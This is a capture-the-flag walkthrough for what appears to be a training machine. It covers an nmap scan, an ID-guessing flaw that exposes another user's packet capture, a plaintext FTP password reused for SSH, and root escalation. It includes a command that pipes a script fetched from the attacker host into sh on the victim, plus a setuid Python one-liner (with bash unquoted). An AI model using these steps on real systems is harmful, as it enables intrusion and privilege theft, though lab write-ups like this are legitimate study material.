**How many TCP ports are open?**
In this case we nmap with:  `nmap 'ip' --open` we'll get 
`PORT   STATE SERVICE`  
`21/tcp open  ftp`  
`22/tcp open  ssh`  
`80/tcp open  http`
meaning we have 3 open ports.
Recommendation:
use instead: sudo nmap --open -Pn -sC -sV ip
-Pn works to find alive host even if they dont respond after the default ping nmap does.

**After running a "Security Snapshot", the browser is redirected to a path of the format `/[something]/[id]`, where `[id]` represents the id number of the scan. What is the `[something]`?**
http://10.129.171.145/data/1 in this case something is **data**

**Are you able to get to other users' scans?**
Yes, we can lookup into different scans by changing the id after the /data/.

**What is the ID of the PCAP file that contains sensative data?**
0, we change the url into /data/0 after that we move into Securiy Snapshot tab and click on Download, it'll download a .pcap file (Wireshark).

**Which application layer protocol in the pcap file can the sensetive data be found in?**
open the 0.pcap file with wireshark or just look into it with a cat command, inside we can find ftp packets, which contains sensitive data of a user called "nathan".
So, the answer is "ftp (port 21)".

**We've managed to collect nathan's FTP password. On what other service does this password work?**
`22/tcp open  ssh`

**Submit the flag located in the nathan user's home directory.**
Connect into ssh with the user nathan and the same password we previously used with ftp "Buck3tH4TF0RM3!".

**What is the full path to the binary on this machine has special capabilities that can be abused to obtain root privileges?**
Here we have to use a script called linPeas.sh, to use it first clone the repository into the attack machine with:
- curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh -o /tmp/linpeas.sh
Asing execution permissions:
- chmod +x /tmp/linpeas.sh
- /tmp/linpeas.sh

Then start a python web server with: 
python3 -m http.server 8000 

Finally, execute linpeas into the victim with: 
curl http://**our_current_attack_ip**/linpeas.sh | sh

We, will get a PE (privilege escalation) in the directory:
**/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip**

sooo, look into cap_setuid, it means we can change the uid into (0, roots uid).
use:
python3.8 -c 'import os; os.setuid(0); os.system(bash)'

comprobe with: whoami, and as we can see we are now root users >:), finally navigate into root's home /root, and look up for the flag. That's all.
